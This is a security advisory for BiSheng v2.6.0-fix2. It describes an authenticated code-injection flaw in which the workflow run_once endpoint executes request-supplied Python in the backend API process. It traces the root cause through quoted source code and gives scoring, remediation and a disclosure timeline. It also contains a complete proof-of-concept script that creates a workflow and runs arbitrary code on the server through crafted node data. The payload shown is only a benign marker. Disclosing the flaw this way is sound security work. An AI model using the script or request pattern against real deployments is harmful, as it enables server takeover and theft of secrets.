# BiSheng v2.6.0-fix2 run_once CodeNode executes arbitrary Python (CWE-94, CVSS 8.8)

## Summary

BiSheng v2.6.0-fix2 exposes a single-node workflow debug endpoint, POST /api/v1/workflow/run_once, that compiles and executes a Python code node supplied entirely in the request body inside the backend API process. Any authenticated non-administrator user can exploit it: self-service workflow creation gives the creator edit_app on the workflow they create, and the endpoint never checks the request-supplied node definition against the saved flow, so the target flow may contain no code node at all. The attacker obtains arbitrary Python execution, and therefore operating-system command execution, as the backend service account, with the attacker-controlled code output echoed in the HTTP response.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: workflow API, POST /api/v1/workflow/run_once, and the workflow CodeNode implementation
CWE: CWE-94 (primary), CWE-95

ROOT CAUSE

The endpoint accepts a complete node definition from the request body and requires only a valid session:

    src/backend/bisheng/api/v1/workflow.py:149-157
    @router.post('/run_once', status_code=200)
    def run_once(request: Request, login_user: UserPayload = Depends(UserPayload.get_login_user),
                 node_input: Optional[dict] = None,  # Input parameters of the node
                 node_data: dict = None,
                 workflow_id: str = Body(..., description='The WorkflowID')):
        """ Single node operation """
        result = WorkFlowService.run_once(login_user, node_input, node_data, workflow_id)

        return resp_200(data=result)

The service checks only that the caller has edit_app on the named workflow, then deserializes the client-supplied node definition and instantiates it:

    src/backend/bisheng/api/services/workflow.py:775-787
    def run_once(cls, login_user: UserPayload, node_input: dict[str, any], node_data: dict[any, any], workflow_id: str):
        workflow_info = FlowDao.get_flow_by_id(workflow_id)
        if not workflow_info:
            raise NotFoundError()
        if not ApplicationPermissionService.has_any_permission_sync(
            login_user,
            "workflow",
            str(workflow_info.id),
            ["edit_app"],
        ):
            raise UnAuthorizedError()

        node_data = BaseNodeData(**node_data.get("data", {}))

    src/backend/bisheng/api/services/workflow.py:791-801
        node = NodeFactory.instance_node(
            node_type=node_data.type,
            node_data=node_data,
            user_id=login_user.user_id,
            workflow_id=workflow_info.id,
            workflow_name=workflow_info.name,
            graph_state=graph_state,
            target_edges=None,
            max_steps=233,
            callback=base_callback,
        )

    src/backend/bisheng/api/services/workflow.py:814
        result = node._run(exec_id)

The node definition is fully attacker-controlled. BaseNodeData permits arbitrary group_params and params, and BaseNode copies every supplied param value into node_params:

    src/backend/bisheng/workflow/common/node.py:48-56
    class BaseNodeData(BaseModel):
        id: str = Field(default="", description="Unique id for node")
        type: str = Field(..., description="Node type")
        name: Optional[str] = Field(default="", description="Node name")
        description: Optional[str] = Field(default="", description="Node description")
        group_params: Optional[List[NodeGroupParams]] = Field(default=None, description="Node group params")
        tab: Optional[dict] = Field({}, description="tab config")
        tool_key: Optional[str] = Field("", description="unique tool id, only for tool node")
        v: Optional[int] = Field(default=0, description="node version")

    src/backend/bisheng/workflow/nodes/base.py:85-92
    def init_data(self):
        """Unified parameter processing, nodes with special needs can be processed when initializing themselves"""
        if not self.node_data.group_params:
            return

        for one in self.node_data.group_params:
            for param_info in one.params:
                self.node_params[param_info.key] = copy.deepcopy(param_info.value)

For type "code", NodeFactory returns CodeNode, whose constructor reads the supplied "code" parameter, builds a parser, and parses immediately:

    src/backend/bisheng/workflow/nodes/node_manage.py:27-30, 39-43
        NodeType.CODE.value: CodeNode,
    ...
        def instance_node(cls, node_type: str, **kwargs) -> 'BaseNode':
            node_class = cls.get_node_class(node_type)
            if node_class is None:
                raise Exception(f'Unknown node type:{node_type}')
            return node_class(**kwargs)

    src/backend/bisheng/workflow/nodes/code/code.py:9-17
    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._code_input = self.node_params['code_input']
        self._code = self.node_params['code']
        self._code_output = self.node_params['code_output']

        self._code_parser = CodeParser(self._code)

        self._parse_code()

The parser calls ast.parse and then compile()+exec() on every function and class in the supplied source; imports are resolved with importlib.import_module:

    src/backend/bisheng/workflow/nodes/code/code_parse.py:50
        return ast.parse(self.code)

    src/backend/bisheng/workflow/nodes/code/code_parse.py:71-72
                try:
                    self.exec_globals[alias.asname or alias.name] = importlib.import_module(alias.name)

    src/backend/bisheng/workflow/nodes/code/code_parse.py:87-97
    def parse_functions(self, node: ast.FunctionDef) -> None:
        """
        Extracts "functions" from the code.
        """
        compiled_func = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
        exec(compiled_func, self.exec_globals, self.exec_locals)

    def parse_classes(self, node: ast.ClassDef) -> None:
        compiled_class = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
        exec(compiled_class, self.exec_globals, self.exec_locals)
        self.exec_globals[node.name] = self.exec_locals[node.name]

Finally, _run executes the supplied main function:

    src/backend/bisheng/workflow/nodes/code/code.py:31-37
    def _run(self, unique_id: str):
        main_params = self._parse_code_input()

        main_ret = self._code_parser.exec_method('main', **main_params)
        main_ret = self._parse_code_output(main_ret)

        return main_ret

There is no sandbox, no builtins restriction, no import allowlist, no AST filtering, and no container or seccomp boundary. The code runs in the same process that serves the HTTP API.

The authorization gate is trivially available to any ordinary user. Creating a workflow sets the caller as owner and grants the editor/owner permission set, which includes edit_app:

    src/backend/bisheng/api/services/flow.py:321-326
    def create_flow_hook(cls, request: Request, login_user: UserPayload, flow_info: Flow) -> bool:
        logger.info(f'create_flow_hook flow: {flow_info.id}, user_payload: {login_user.user_id}')

        # F008: Write owner tuple to OpenFGA (INV-2)
        from bisheng.permission.domain.services.owner_service import OwnerService
        OwnerService.write_owner_tuple_sync(login_user.user_id, 'workflow', str(flow_info.id))

    (The `F008` and `INV-2` annotations inside this quoted comment are upstream source comments, not identifiers used by this report.)

    src/backend/bisheng/permission/domain/application_permission_template.py:19-23, 35-46
        'editor': {
            'view_app',
            'use_app',
            'edit_app',
        },
    ...
        'owner': {
            'view_app',
            'use_app',
            'edit_app',
            'delete_app',
            ...
        },

If the OpenFGA owner-tuple write fails, the permission service falls back to the database creator field, which is also the caller:

    src/backend/bisheng/permission/domain/services/permission_service.py:1008-1030
        creator_id = await cls._get_resource_creator(object_type, object_id)
        if creator_id is not None and creator_id == user_id:
            # (lines 1010-1020: upstream comment block on the creator safety net, elided here)
            if (
                object_type == "knowledge_space"
                or not require_no_active_owner
                or not await cls._resource_has_active_owner(
                    object_type,
                    object_id,
                    exclude_user_id=user_id,
                )
            ):
                return PermissionLevel.owner.value

Self-registration is open by default; once the initial administrator (user 1) exists, a new registrant receives only the DefaultRole:

    src/backend/bisheng/user/domain/services/user.py:274-287
        admin = await UserDao.aget_user(1)
        if admin:
            db_user = await UserDao.add_user_and_default_role(db_user)
            await LegacyRBACSyncService.sync_user_auth_created(
                db_user.user_id,
                [DefaultRole],
            )
        else:
            db_user.user_id = 1
            db_user = await UserDao.add_user_and_admin_role(db_user)
            await LegacyRBACSyncService.sync_user_auth_created(
                db_user.user_id,
                [AdminRole],
            )

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "run_once is a debug helper for workflow authors, and authors are trusted." The only check is edit_app on the named workflow. Any ordinary user can create a workflow through the self-service create endpoint and becomes its owner/editor, so "author" is every authenticated tenant user. More importantly, the endpoint never reconciles the supplied node definition with the saved flow: dynamically, flow.data and flowversion.data were NULL before and after execution, and the executed code existed only in the request body.
- "The code node is an intended product feature, so executing code is expected." The feature is intended for a workflow author to run their own code while editing. The product provides no isolation at all: no builtins restriction, no import allowlist, no AST filtering, no separate process or container, and no seccomp/capability drop. The trust boundary should be the tenant user, but the server process executes that tenant's code with the server's own privileges. A tenant-code execution feature without a tenant boundary is a code-injection vulnerability.
- "The edit_app permission is sufficient authorization." edit_app controls who may edit a workflow. It does not authorize executing request-supplied code as the backend service account, and it is automatically granted to the creator of any self-created workflow. The endpoint additionally trusts code that the saved workflow does not contain, so the permission is applied to a resource that has no relationship to the executed code.
- "Execution happens in a sandboxed background worker." We confirmed the opposite dynamically: the marker appeared in the backend API container and was absent from the Celery worker; the returned hostname and process id identified the backend uvicorn process, and the same container hostname differed from the worker's. The API process holds application secrets and database credentials.
- "Only a shell command works, not arbitrary Python." Two independent payloads executed: one using os.system and one using only Python's built-in open(). The response echoed the attacker-selected code_output, giving a data-exfiltration channel in addition to execution.
- "The attacker needs administrator rights or a specially prepared workflow." We verified with genuinely self-registered ordinary users (role_id=2 DefaultRole; the admin endpoint rejected them), each creating a fresh flow with no saved nodes. No administrator, pre-existing code node, LLM, embedding model, or known identifier was required.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment with the /api/v1 API exposed (the shipped compose publishes the backend on 7860).
  - A valid session for any ordinary, non-administrator account. Self-service registration via POST /api/v1/user/regist is open by default and assigns the DefaultRole; a captcha may be required by configuration. The session value is supplied through an environment variable, never hardcoded.
  - No LLM, embedding model, or other model fixture is involved.
  - No known workflow id is required: the script creates its own workflow.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose's default backend image tag is v2.6.0-fix, so pin or override the image to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.
  - Python 3.8+ with the standard library only.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_COOKIE='access_token_cookie=<session value>'
    (Windows cmd: set BISHENG_BASE=... and set BISHENG_COOKIE=... PowerShell: $env:BISHENG_BASE="..." and $env:BISHENG_COOKIE="...")

Save the following as poc_bisheng_run_once_code.py, then run:
    python3 poc_bisheng_run_once_code.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 run_once CodeNode executes arbitrary Python (CWE-94, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
TAG = secrets.token_hex(6)
MARKER = "BISHENG_MARKER_" + TAG
FLOW_NAME = "bisheng-marker-" + TAG

def request(method, path, body=None, cookie=None, timeout=60):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def parse(raw):
    try:
        return json.loads(raw)
    except Exception:
        return {}

def create_flow():
    status, raw = request("POST", "/api/v1/workflow/create", {"name": FLOW_NAME}, COOKIE)
    body = parse(raw)
    flow_id = (body.get("data") or {}).get("id")
    print("[*] create flow: HTTP %s flow_id=%s" % (status, flow_id))
    return flow_id

def start_node():
    return {
        "data": {
            "id": "probe_start",
            "type": "start",
            "name": "probe_start",
            "v": 1,
            "group_params": [{
                "params": [
                    {"key": "guide_word", "value": ""},
                    {"key": "guide_question", "value": ""},
                    {"key": "preset_question", "value": []},
                ]
            }],
        }
    }

def code_node():
    code = (
        "import os\n"
        "import socket\n"
        "import tempfile\n"
        "def main():\n"
        "    path = os.path.join(tempfile.gettempdir(), 'bisheng_marker_' + " + repr(TAG) + ")\n"
        "    with open(path, 'w') as handle:\n"
        "        handle.write(" + repr(MARKER) + ")\n"
        "    with open(path) as handle:\n"
        "        value = handle.read()\n"
        "    os.remove(path)\n"
        "    return {'out': value, 'host': socket.gethostname(), 'cwd': os.getcwd()}\n"
    )
    return {
        "data": {
            "id": "probe_code",
            "type": "code",
            "name": "probe_code",
            "v": 1,
            "group_params": [{
                "params": [
                    {"key": "code", "value": code},
                    {"key": "code_input", "value": []},
                    {"key": "code_output", "value": [
                        {"key": "out"}, {"key": "host"}, {"key": "cwd"}
                    ]},
                ]
            }],
        }
    }

def find_code_output(node):
    found = []
    def walk(value):
        if isinstance(value, dict):
            if value.get("key") == "code_output":
                found.append(value.get("value"))
            for item in value.values():
                walk(item)
        elif isinstance(value, list):
            for item in value:
                walk(item)
    walk(node)
    return found

def run_once(flow_id, node_data, cookie):
    body = {"workflow_id": flow_id, "node_input": {}, "node_data": node_data}
    return request("POST", "/api/v1/workflow/run_once", body, cookie)

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; set it to an ordinary user's session cookie value.")
    sys.exit(2)

# Case A: the endpoint requires authentication.
status, raw = run_once("0" * 32, code_node(), None)
print("[*] A no session: HTTP %s" % status)

# Case B: the attacker creates a workflow they own.
flow_id = create_flow()
if not flow_id:
    print("[!] flow creation failed; aborting")
    sys.exit(1)

# Case C: a start node runs but executes no supplied code.
status, raw = run_once(flow_id, start_node(), COOKIE)
body = parse(raw)
print("[*] C start node: HTTP %s business status_code %s"
      % (status, body.get("status_code")))

# Case D: a request-supplied code node executes in the backend process.
status, raw = run_once(flow_id, code_node(), COOKIE)
body = parse(raw)
outputs = find_code_output(body.get("data"))
print("[*] D code node: HTTP %s business status_code %s"
      % (status, body.get("status_code")))
print("    code_output: %s" % outputs)
executed = any(isinstance(value, dict) and value.get("out") == MARKER
               for value in outputs)
print("[*] marker echoed by the server: %s" % executed)

# Cleanup: delete the workflow the script created. This is best-effort and
# must not affect the verification result.
cleanup_status, raw = request("DELETE", "/api/v1/flows/" + flow_id, None, COOKIE)
print("[*] cleanup delete flow: HTTP %s" % cleanup_status)
if cleanup_status != 200:
    print("[!] warning: cleanup delete failed; remove the flow manually if needed")
print("[*] the payload removed its own marker file inside the server process")

if not executed:
    sys.exit(1)
```

Expected result:
  - A returns HTTP 401: the endpoint requires a valid session.
  - B returns HTTP 201 and a workflow id owned by the caller.
  - C returns HTTP 200 with business status_code 200 and no marker, because the start node executes nothing.
  - D returns HTTP 200 with business status_code 200; code_output.out equals the unique BISHENG_MARKER_ value, and code_output.host / code_output.cwd are those of the backend API process. The marker file is written and read back inside that process and then removed by the payload.
  - In the 2026-11-19 dynamic verification this was reproduced twice with genuinely self-registered ordinary users (user_id=4 and user_id=6, userrole.role_id=2 only, admin endpoint rejected with status_code 500 "Quit that"). The unique marker appeared byte-identically in the backend container and was absent from the Celery worker; flow.data and flowversion.data were NULL before and after execution; the same request against an admin-owned flow returned business status_code 403 "No permission to operate"; and a no-session request returned HTTP 401. No LLM or embedding model was used.
  - If cleanup cannot delete the flow, remove the workflow named bisheng-marker-<tag> from the UI or database.

## Impact

Vulnerability class: code injection (CWE-94), with eval/exec injection (CWE-95) in the workflow CodeNode parser. A request-supplied code node is compiled and executed in the backend API process without any isolation.

Who is affected: deployments that expose /api/v1 to more than one user or allow self-registration. Any authenticated non-administrator account can create its own workflow (the create endpoint is self-service and quota-only) and therefore obtain edit_app on that workflow, which is the only check made by run_once. No administrator, special workflow, LLM, or embedding model is needed. Default deployments that leave self-registration open are directly exposed.

Attacker capabilities:
  - Execute arbitrary Python as the backend service account.
  - Run operating-system commands, read and write files, and reach the network from the API container.
  - Read application secrets and configuration available to the API process, and use its database and service credentials.
  - Modify or delete workflow and tenant data through the application's own database connections.
  - Read the attacker-selected code_output echoed in the HTTP response, which provides a data-exfiltration channel.
  - Crash or exhaust the API process, affecting availability.

CVSS 3.1: 8.8 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
  AV:N  the endpoint is reachable over the network on the API port
  AC:L  a single crafted request; no race, configuration, or special condition is required beyond an ordinary account
  PR:L  the attacker must hold an authenticated ordinary-user session; self-registration is open by default, but an account is still required
  UI:N  no other user interaction is required
  S:U   the code runs inside the API application's own security scope and uses that application's privileges
  C:H   arbitrary code can read all data and secrets available to the API process
  I:H   arbitrary code can modify files, database rows, and remote resources
  A:H   arbitrary code can terminate or exhaust the API process

Alternative scoring:
  - If the backend process is treated as a separate security scope from the tenant data, S:C gives CVSS 3.1 9.9 (Critical) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H).
  - If availability is treated as unaffected because the demonstrated marker payload is benign, A:N gives CVSS 3.1 8.1 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N); arbitrary code can in fact terminate the process, so A:H is the primary.
  - If a race or deployment-specific condition were required, AC:H gives CVSS 3.1 7.5 (High) (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H); the request path is deterministic, so AC:L is the primary.
  - If a self-registered account is treated as no privilege at all, PR:N gives CVSS 3.1 9.8 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H); the account requirement is real, so PR:L is the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None on the 2.6.x release line; v2.6.0-fix3 contains a source-level code-node sandbox patch in `code_parse.py` (not dynamically tested); 3.0.x untested. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(5.873119 + 2.835255) = 8.8.

## Remediation

1. Do not accept a complete node definition from the client. For run_once, load the node by id from the saved flow version, verify that it belongs to the named workflow, and reject any mismatch.
2. If single-node debugging must accept client-supplied code, execute code nodes in an isolated sandbox: a separate unprivileged process or container with no network, a read-only filesystem, dropped capabilities, and resource limits. Never execute tenant code in the HTTP API process.
3. Restrict code execution to the workflow owner/editor and to draft workflows, and gate the feature behind an explicit administrator-controlled setting that is off by default.
4. Apply an AST and builtins allowlist plus an import policy to code nodes, and reject any use of compile/exec/eval on untrusted input in the request path.
5. Run the API process as a non-root user with minimal filesystem and network privileges, and ensure it does not hold credentials beyond those needed for its own role.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-94 | Improper Control of Generation of Code | Primary weakness: the root cause described in Details. |
| 2 | CWE-95 | Improper Neutralization of Directives in Dynamically Evaluated Code | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-24 | Reported privately to the vendor (GitHub Security Advisory GHSA-w72p-77rv-8m4r) |
| 2026-12-09 | This advisory published (vendor's 10-business-day response window expired 2026-12-08 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2943](https://github.com/dataelement/bisheng/issues/2943)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
